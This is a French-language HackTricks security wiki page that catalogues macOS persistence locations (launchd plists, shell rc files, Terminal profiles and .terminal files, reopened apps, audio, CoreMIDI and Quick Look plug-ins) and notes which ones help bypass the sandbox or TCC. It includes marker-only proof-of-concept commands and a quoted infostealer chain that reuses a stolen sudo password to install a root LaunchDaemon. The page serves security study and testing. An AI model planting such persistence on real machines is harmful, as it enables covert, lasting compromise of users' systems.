# <span class="translation-source-anchor" id="macos-auto-start"></span>Démarrage automatique de macOS

{{#include ../banners/hacktricks-training.md}}

Cette section s'appuie largement sur la série d’articles de blog [**Au-delà des bons vieux LaunchAgents**](https://theevilbit.github.io/beyond/). Son objectif est de repérer les emplacements où l’écriture d’un fichier peut entraîner une exécution de code ultérieure, l’événement qui déclenche cette exécution et les autorisations requises. La présence d’un emplacement ne prouve pas que le mécanisme est activé. Les vérifications locales indiquées ci-dessous ont été effectuées sur macOS 26.5.2 (5 octobre 2026) ; elles ne permettent pas d’établir le comportement de toutes les versions de macOS.

> [!NOTE]
> « Déclenché par écriture » ne signifie pas toujours « s’exécute immédiatement après l’écriture ». Certains emplacements ne sont lus qu’à la connexion, au démarrage d’une application spécifique ou lorsque l’utilisateur effectue une action. Un contenu exécutable modifiable dans une tâche déjà configurée est également différent de l’autorisation d’enregistrer une nouvelle tâche. Faites un essai dans un compte jetable ou une machine virtuelle avant de vous fier à une technique.

## <span class="translation-source-anchor" id="sandbox-bypass"></span>Contournement du bac à sable

> [!TIP]
> Vous trouverez ici des emplacements de démarrage utiles pour le **contournement du bac à sable** , qui vous permettent de simplement exécuter quelque chose en **l’écrivant dans un fichier** et en **attendant** une **action** **très courante**, un **délai déterminé** ou une **action que vous pouvez généralement effectuer** depuis un bac à sable sans avoir besoin des autorisations root.

### Launchd

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations"></span>Emplacements

- **`/Library/LaunchAgents`**
  - **Déclencheur** : connexion de l’utilisateur (ou enregistrement explicite)
  - Autorisations root requises
- **`/Library/LaunchDaemons`**
  - **Déclencheur** : démarrage du système (ou enregistrement explicite)
  - Autorisations root requises
- **`/System/Library/LaunchAgents`**
  - **Déclencheur** : connexion de l’utilisateur ; emplacement système Apple protégé
- **`/System/Library/LaunchDaemons`**
  - **Déclencheur** : démarrage du système ; emplacement système Apple protégé
- **`~/Library/LaunchAgents`**
  - **Déclencheur** : nouvelle connexion

Il n’existe pas d’emplacement `~/Library/LaunchDaemons` analysé par `launchd`. Les tâches par utilisateur se trouvent dans `~/Library/LaunchAgents` ; le répertoire des démons système est `/Library/LaunchDaemons`. Le [guide de démarrage launchd d’Apple](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html) documente les emplacements analysés.

> [!TIP]
> Fait intéressant, **`launchd`** contient une liste de propriétés intégrée dans la section Mach-O `__Text.__config`, qui répertorie d’autres services bien connus que launchd doit démarrer. De plus, ces services peuvent contenir les clés `RequireSuccess`, `RequireRun` et `RebootOnSuccess`, qui signifient qu’ils doivent être exécutés et se terminer avec succès.
>
> Bien sûr, il ne peut pas être modifié en raison de la signature du code.

#### <span class="translation-source-anchor" id="description--exploitation"></span>Description et exploitation

**`launchd`** est le **premier** **processus** exécuté par le noyau d’OS X au démarrage et le dernier à se terminer à l’arrêt. Il doit toujours avoir le **PID 1**. Ce processus va **lire et exécuter** les configurations indiquées dans les **listes de propriétés** **ASEP** situées dans :

- `/Library/LaunchAgents` : agents par utilisateur installés par l’administrateur
- `/Library/LaunchDaemons` : démons à l’échelle du système installés par l’administrateur
- `/System/Library/LaunchAgents` : agents par utilisateur fournis par Apple.
- `/System/Library/LaunchDaemons` : démons à l’échelle du système fournis par Apple.

Lorsqu’un utilisateur ouvre une session, `launchd` charge les listes de propriétés dans son répertoire `~/Library/LaunchAgents` avec les autorisations de cet utilisateur. Les tâches sont lancées en fonction de leurs clés ; le simple chargement d’une liste de propriétés n’entraîne pas l’exécution immédiate d’un processus.

La **principale différence entre les agents et les démons est que les agents sont chargés à l’ouverture de session de l’utilisateur, tandis que les démons sont chargés au démarrage du système** (car certains services, comme ssh, doivent être exécutés avant qu’un utilisateur n’accède au système). Les agents peuvent également utiliser l’interface graphique, tandis que les démons doivent s’exécuter en arrière-plan.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

Chaque élément de `ProgramArguments` est un argument distinct ; `launchd` n’interprète pas une chaîne unique comme une commande shell. L’exemple corrigé ci-dessus peut faire l’objet d’une vérification syntaxique sans être chargé, à l’aide de `plutil -lint /path/to/example.plist`. Consultez la page de manuel locale `man launchd.plist` pour en savoir plus sur `ProgramArguments`, `RunAtLoad` et `KeepAlive`.

#### <span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>Déclencheurs d’événements de fichier dans les tâches existantes

Un agent ou démon **déjà chargé** peut utiliser `WatchPaths` pour démarrer lorsqu’un chemin spécifié change. `QueueDirectories` lance une tâche tant qu’un répertoire n’est pas vide ; `StartOnMount` la lance lorsqu’un volume est monté. Le [guide d’Apple sur launchd](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) contient des exemples utilisant `WatchPaths` et `QueueDirectories`. Une écriture dans un fichier surveillé déclenche la **tâche déjà configurée** ; elle ne permet l’exécution de code arbitraire que si l’auteur de l’écriture peut également contrôler l’exécutable ou le script de la tâche, ou les données qu’elle interprète. Le simple fait d’écrire une nouvelle liste de propriétés en dehors d’un emplacement analysé ou enregistré ne la charge pas.

Cette preuve de concept à nettoyage automatique enregistre un **agent utilisateur temporaire** au nom unique, modifie uniquement son propre fichier surveillé, puis supprime l’agent. Elle a été exécutée avec succès sur macOS 26.5.2, sans déconnexion ni redémarrage :

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

L’exécution locale a affiché `watch fired: True`, et `bootout` a réussi. `launchctl bootstrap` est utilisé ici uniquement dans le cadre de la preuve de concept isolée ; il n’est **pas** nécessaire pour une tâche déjà chargée. Pour évaluer sans risque une tâche existante, lisez sa liste de propriétés et le chemin résolu de `ProgramArguments`, puis vérifiez si l’exécutable concerné ou le fichier interprété est accessible en écriture, sans le modifier.

Il arrive qu’un **agent doive être exécuté avant l’ouverture de session de l’utilisateur** ; ces agents sont appelés **PreLoginAgents**. Par exemple, cela permet de fournir une technologie d’assistance lors de la connexion. On les trouve également dans `/Library/LaunchAgents` (voir [**ici**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents) un exemple).

> [!TIP]
> Les nouveaux fichiers de configuration de daemons ou d’agents seront **chargés au prochain redémarrage ou à l’aide de** `launchctl load <target.plist>` Il est **également possible de charger des fichiers .plist sans cette extension** avec `launchctl -F <file>` (cependant, ces fichiers plist ne seront pas chargés automatiquement après le redémarrage).\
> Il est également possible de **décharger** avec `launchctl unload <target.plist>` (le processus indiqué sera arrêté),
>
> Pour **vous assurer** qu’il n’y a **rien** (comme une dérogation) qui **empêche** un **agent** ou un **daemon** **de** **fonctionner**, exécutez : `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

Lister tous les agents et daemons chargés par l’utilisateur actuel :

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>Exemple de chaîne malveillante de LaunchDaemons (réutilisation de mot de passe)

Un voleur d’informations macOS récent a réutilisé un **mot de passe sudo capturé** pour déposer un agent utilisateur et un LaunchDaemon root :<sup>[[1]](#references)</sup>

- Écrire la boucle de l’agent dans `~/.agent` et la rendre exécutable.
- Générer un plist dans `/tmp/starter` qui pointe vers cet agent.
- Réutiliser le mot de passe volé avec `sudo -S` pour le copier dans `/Library/LaunchDaemons/com.finder.helper.plist`, définir `root:wheel` et le charger avec `launchctl load`.
- Démarrer l’agent discrètement via `nohup ~/.agent >/dev/null 2>&1 &` pour détacher la sortie.

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> Un plist de daemon placé dans `/Library/LaunchDaemons` n’est pas sécurisé simplement parce qu’il appartient à un utilisateur. `launchd` exige une propriété et des autorisations adaptées pour les tâches système et peut rejeter un plist non sécurisé. Un daemon appartenant à root s’exécute normalement en tant que root, sauf si sa configuration sélectionne un autre compte. Vérifiez `UserName`, `GroupName`, la propriété et les diagnostics de `launchctl` de la tâche ; ne déduisez pas l’identité d’exécution du seul nom du propriétaire du plist.

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>Plus d’informations sur launchd

**`launchd`** est le **premier** processus en mode utilisateur lancé par le **noyau**. Le démarrage du processus doit être **réussi** et il **ne peut ni se terminer ni planter**. Il est même **protégé** contre certains **signaux d’arrêt**.

L’une des premières choses que `launchd` ferait serait de **démarrer** tous les **daemons** , par exemple :

- **Daemons temporisés** exécutés à une heure donnée :
  - `com.apple.atrun.plist` appelle `/usr/libexec/atrun` avec `StartInterval = 30` secondes dans macOS 26.5.2 ; son état d’activation effectif peut différer de la clé `Disabled` du plist, car launchd conserve les dérogations séparément.
  - `com.vix.cron.plist` appelle `/usr/sbin/cron` lorsque `/usr/lib/cron/tabs` contient des tâches. `com.apple.systemstats.daily` est un autre service planifié, et non le daemon cron.
- **Les démons réseau** comme :
  - `org.cups.cups-lpd` : écoute en TCP (`SockType: stream`) avec `SockServiceName: printer`
    - SockServiceName doit être un port ou un service défini dans `/etc/services`
  - `com.apple.xscertd.plist` : écoute sur le port TCP 1640
- **Les démons de chemin** , exécutés lorsqu’un chemin spécifié change :
  - `com.apple.postfix.master` : surveille le chemin `/etc/postfix/aliases`
- **Démons de notifications IOKit** :
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Port Mach :**
  - `com.apple.xscertd-helper.plist` : l’entrée `MachServices` indique le nom `com.apple.xscertd.helper`
- **UserEventAgent :**
  - Cela diffère du précédent. Il fait démarrer des applications par launchd en réponse à un événement spécifique. Cependant, dans ce cas, le binaire principal concerné n’est pas `launchd`, mais `/usr/libexec/UserEventAgent`. Il charge des plug-ins depuis le dossier restreint par SIP /System/Library/UserEventPlugins/, où chaque plug-in indique son initialiseur dans la clé `XPCEventModuleInitializer` ou, dans le cas des anciens plug-ins, dans le dictionnaire `CFPluginFactories`, sous la clé `FB86416D-6164-2070-726F-70735C216EC0` de son `Info.plist`.

### <span class="translation-source-anchor" id="shell-startup-files"></span>fichiers de démarrage du shell

Article : [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
Article (xterm) : [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - Mais vous devez trouver une application qui contourne TCC et exécute un shell chargeant ces fichiers

#### <span class="translation-source-anchor" id="locations-1"></span>Emplacements

- **`~/.zshenv`** (ou une version compilée plus récente **`~/.zshenv.zwc`**)
  - **Déclencheur** : toute invocation ordinaire de zsh, y compris une invocation non interactive avec `zsh -c` ; `zsh -f` ignore les fichiers de démarrage de l’utilisateur.
- **`~/.zshrc`**
  - **Déclencheur** : démarrage d’un zsh interactif.
- **`~/.zprofile`, `~/.zlogin`**
  - **Déclencheur** : démarrage d’un zsh de connexion ; ces fichiers sont lus avant et après `.zshrc`, respectivement.
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **Déclencheur** : ouvrir un terminal avec zsh
  - Privilèges root requis
- **`~/.zlogout`**
  - **Déclencheur** : un zsh de connexion se ferme normalement, pas à chaque fermeture de terminal ou de shell.
- **`/etc/zlogout`**
  - **Déclencheur** : fermer un terminal avec zsh
  - Privilèges root requis
- Éventuellement plus d’informations dans : **`man zsh`**
- **`~/.bashrc`**
  - **Déclencheur** : démarrer Bash interactif **sans connexion** . Bash interactif de connexion ne le lit que si un fichier de connexion le source explicitement.
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **Déclencheur** : démarrer Bash de connexion ; le premier fichier lisible dans cet ordre est exécuté. `~/.profile` est ignoré si l’un des fichiers précédents existe.
- **`/etc/profile`**
  - **Déclencheur** : démarrer Bash de connexion ; sa modification nécessite les privilèges root.
- **`~/.tcshrc`** ou, s’il est absent, **`~/.cshrc`**
  - **Déclencheur** : démarrer `tcsh`, y compris un `tcsh -c` non interactif sur ce Mac. L’utilisateur doit effectivement invoquer `tcsh` ; ce n’est pas le shell par défaut de macOS.
- **`~/.login`**
  - **Déclencheur** : démarrer un `tcsh` de connexion après son fichier rc.
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **Déclencheur** : devrait se déclencher avec xterm, mais celui-ci **n’est pas installé** et, même après son installation, cette erreur est générée : xterm : `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="description--exploitation-1"></span>Description et exploitation

Lors du lancement d’un environnement shell tel que `zsh` ou `bash`, **certains fichiers de démarrage sont exécutés**. macOS utilise actuellement `/bin/zsh` comme shell par défaut. Le fait que Terminal ou SSH lance un shell de connexion ou interactif dépend de sa configuration ; ne supposez pas que tous les fichiers ci-dessus sont exécutés à chaque session. Bien que `bash` et `sh` soient également présents dans macOS, ils doivent être invoqués explicitement pour être utilisés.<sup>[[2]](#references)</sup> La [référence des fichiers de démarrage de zsh](https://zsh.sourceforge.io/Doc/Release/Files.html) précise l’ordre, la substitution `ZDOTDIR` et la règle `.zwc`.

L’expérience en lecture seule suivante a utilisé un `ZDOTDIR` temporaire sur macOS 26.5.2. Elle montre quels fichiers utilisateur ont été lus ; aucun véritable fichier de démarrage du shell n’a été modifié :

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

L’ordre observé était `-c` : `zshenv` ; `-ic` : `zshenv zshrc` ; `-lc` : `zshenv zprofile zlogin` ; `-lic` : `zshenv zprofile zshrc zlogin zlogout`. `ZDOTDIR` doit déjà pointer vers le répertoire de remplacement ; il ne suffit pas d’écrire des fichiers dans un répertoire quelconque.

La [référence de démarrage de Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) distingue les shells de connexion des shells interactifs. Sur la machine de test macOS 26.5.2, un `HOME` isolé contenant les quatre fichiers de démarrage utilisateur a produit les résultats suivants : `bash -c` → aucun, `bash -ic` → `.bashrc`, `bash -lc` et `bash -lic` → `.bash_profile` uniquement. La suppression de `.bash_profile` a amené Bash de connexion à lire `.bash_login`, puis `.profile` après la suppression de celui-ci également. `BASH_ENV` peut indiquer à Bash non interactif un fichier à lire, mais cette variable d’environnement doit déjà être définie dans le processus appelant. Une commande `exit` explicite dans Bash de connexion peut également charger `~/.bash_logout`.

Le manuel local de `tcsh(1)` décrit son ordre de démarrage distinct. Avec un `HOME` temporaire, `/bin/tcsh -c :` a lu `.tcshrc`, ou `.cshrc` en l’absence de `.tcshrc`. Un `tcsh` de connexion temporaire a lu `.tcshrc` et `.login`. Ces vérifications ont créé et supprimé uniquement des fichiers temporaires.

### <span class="translation-source-anchor" id="re-opened-applications"></span>Applications rouvertes

> [!CAUTION]
> Lors des tests, configurer l’exploitation indiquée puis se déconnecter et se reconnecter, voire redémarrer, n’a pas permis d’exécuter l’application. Il se peut que l’application doive être en cours d’exécution au moment de ces actions.

**Compte rendu** : [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>Emplacement

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **Déclencheur** : redémarrer en rouvrant les applications

#### <span class="translation-source-anchor" id="description--exploitation-2"></span>Description et exploitation

Toutes les applications à rouvrir se trouvent dans le plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>

Pour que les applications rouvertes lancent la vôtre, il vous suffit d’**ajouter votre application à la liste**.

L’UUID peut être trouvé en listant ce répertoire ou avec `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'`

Pour vérifier quelles applications seront rouvertes, vous pouvez exécuter :

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

Pour **ajouter une application à cette liste** , vous pouvez utiliser :

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>Préférences de Terminal

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - Terminal dispose des autorisations FDA de l’utilisateur qui l’utilise

#### <span class="translation-source-anchor" id="location-1"></span>Emplacement

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **Déclencheur** : ouvrir une nouvelle fenêtre ou un nouvel onglet Terminal avec le profil dont les réglages du shell contiennent la commande de démarrage

#### <span class="translation-source-anchor" id="description--exploitation-3"></span>Description et exploitation

Dans **`~/Library/Preferences`** sont stockées les préférences de l’utilisateur pour les applications. Certaines de ces préférences peuvent contenir une configuration permettant d’**exécuter d’autres applications/scripts**.<sup>[[5]](#references)</sup>

Par exemple, Terminal peut exécuter une commande au démarrage :

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

Cette configuration apparaît comme suit dans le fichier **`~/Library/Preferences/com.apple.Terminal.plist`** :

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

Si le profil concerné contient une commande de démarrage et que Terminal lit cette préférence, une nouvelle session utilisant ce profil peut l’exécuter. Le [guide actuel d’Apple sur Terminal](https://support.apple.com/guide/terminal/trmlshll/mac) documente la commande de démarrage par profil **Shell → Démarrage** . Il ne suffit pas d’ouvrir Terminal sans créer une nouvelle session utilisant ce profil. Les modifications de préférences ci-dessous n’ont **pas** été effectuées sur le Mac de recherche.

Vous pouvez l’ajouter depuis la ligne de commande avec :

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Scripts Terminal / autres extensions de fichier

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - Terminal peut utiliser les autorisations d’accès complet au disque (FDA) de l’utilisateur qui l’utilise

#### <span class="translation-source-anchor" id="location-2"></span>Emplacement

- **N’importe où**
  - **Déclencheur** : ouvrir le fichier `.terminal`, `.command` ou `.tool` concerné

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>Description et exploitation

Si un utilisateur ouvre un fichier de réglages **`.terminal`** , Terminal peut créer une session à partir de son profil ; les fichiers exécutables **`.command`** et **`.tool`** peuvent également s’ouvrir dans Terminal. Il s’agit d’un déclenchement explicite par ouverture de fichier, et non d’une exécution résultant du simple fait d’ouvrir Terminal. Tout accès TCC hérité dépend des autorisations réellement accordées à Terminal et de l’opération tentée. L’exemple historique ci-dessous n’a pas été exécuté sur le Mac de recherche.

Essayez avec :

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

Vous pouvez également utiliser les extensions **`.command`** et **`.tool`** pour des scripts shell classiques ; ils s’ouvriront également dans Terminal.

> [!CAUTION]
> Si Terminal dispose de l’**accès complet au disque** , il pourra effectuer cette action (notez que la commande exécutée sera visible dans une fenêtre de Terminal).

### <span class="translation-source-anchor" id="audio-plugins"></span>Modules audio

Documentation : [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
Compte rendu : [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [🟠](https://emojipedia.org/large-orange-circle)
  - Vous pourriez obtenir des autorisations TCC supplémentaires

#### <span class="translation-source-anchor" id="location-3"></span>Emplacement

- **`/Library/Audio/Plug-Ins/HAL`**
  - Accès root requis
  - **Déclencheur** : le serveur Core Audio charge un plug-in de périphérique HAL compatible ; un redémarrage du serveur peut entraîner une nouvelle détection
- **`/Library/Audio/Plug-ins/Components`**
  - Accès root requis
  - **Déclencheur** : un hôte audio détecte et instancie l’Audio Unit installée
- **`~/Library/Audio/Plug-ins/Components`**
  - **Déclencheur** : un hôte audio détecte et instancie l’Audio Unit installée
- **`/System/Library/Components`**
  - Emplacement fourni par Apple et protégé par le système
  - **Déclencheur** : un hôte audio instancie un composant système correspondant

#### Description

D’après les comptes rendus précédents, il est possible de **compiler certains plug-ins audio** et de les faire charger.<sup>[[6]](#references)[[7]](#references)</sup>

Les plug-ins de périphérique HAL et les Audio Units sont des chemins de chargement distincts. [Le guide d’hébergement des Audio Units d’Apple](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) indique qu’un hôte doit trouver et instancier un composant ; le copier dans un répertoire analysé ou redémarrer `coreaudiod` ne prouve pas, à lui seul, qu’il s’exécute. Les plug-ins AUv2 s’exécutent dans le processus hôte, tandis que [les recommandations actuelles d’Apple sur les Audio Units](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) indiquent que, sous macOS, AUv3 s’exécute par défaut dans un processus distinct. Les contrôles de signature, de bac à sable et de validation des bibliothèques dépendent de l’hôte. Aucun plug-in audio n’a été installé ni exécuté sur le Mac de recherche.

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>Pilotes CoreMIDI (MIDIServer)

Compte rendu : [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
  - Votre code s’exécute dans le processus `MIDIServer`, et non dans le bac à sable de votre application
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` s’exécute avec son propre profil de bac à sable `seatbelt`

#### <span class="translation-source-anchor" id="location-4"></span>Emplacement

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - Aucun accès root requis (inscriptible par l’utilisateur)
  - **Déclencheur** : `MIDIServer` (re)démarre. Il est lancé à la demande la première fois qu’un processus utilise CoreMIDI (ouverture de *Configuration audio et MIDI*, GarageBand, une station de travail audio numérique (DAW) ou une page utilisant WebMIDI)
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - Accès root requis
  - **Déclencheur** : identique à ci-dessus

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>Description et exploitation

Le `MIDIServer` d’Apple (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) charge des bundles de **pilotes** MIDI depuis les répertoires `Audio/MIDI Drivers`. Le binaire est signé par Apple, mais est fourni avec l’autorisation `com.apple.security.cs.disable-library-validation`, ce qui lui permet de charger un bundle **non signé ou signé ad hoc par une autre équipe**, entraînant l’exécution de code au sein d’un processus distinct appartenant à Apple **sans accès root**.<sup>[[53]](#references)</sup>

Vérifié sous macOS 26 (lecture seule) :

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

Un pilote est un bundle standard qui exporte une fabrique `MIDIDriverInterface` ; placer la charge utile dans la fabrique/le constructeur la fait s’exécuter dès que `MIDIServer` énumère les pilotes. Compilez-le, déposez-le dans `~/Library/Audio/MIDI Drivers/Evil.plugin`, puis déclenchez son chargement sans vous déconnecter ni redémarrer :

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plugins"></span>Modules Quick Look

Explication : [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- Utile pour contourner le bac à sable : [✅](https://emojipedia.org/check-mark-button)
- Contournement de TCC : [🟠](https://emojipedia.org/large-orange-circle)
  - Vous pourriez obtenir des accès TCC supplémentaires

#### <span class="translation-source-anchor" id="location-5"></span>Emplacement

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>Description et exploitation

Les modules Quick Look peuvent être exécutés lorsque vous **déclenchez l’aperçu d’un fichier** (appuyez sur la barre d’espace après avoir sélectionné le fichier dans le Finder) et qu’un **module prenant en charge ce type de fichier** est installé.<sup>[[8]](#references)</sup>

Il est possible de compiler votre propre module Quick Look, de le placer dans l’un des emplacements précédents pour le charger, puis d’accéder à un fichier pris en charge et d’appuyer sur la barre d’espace pour le déclencher.

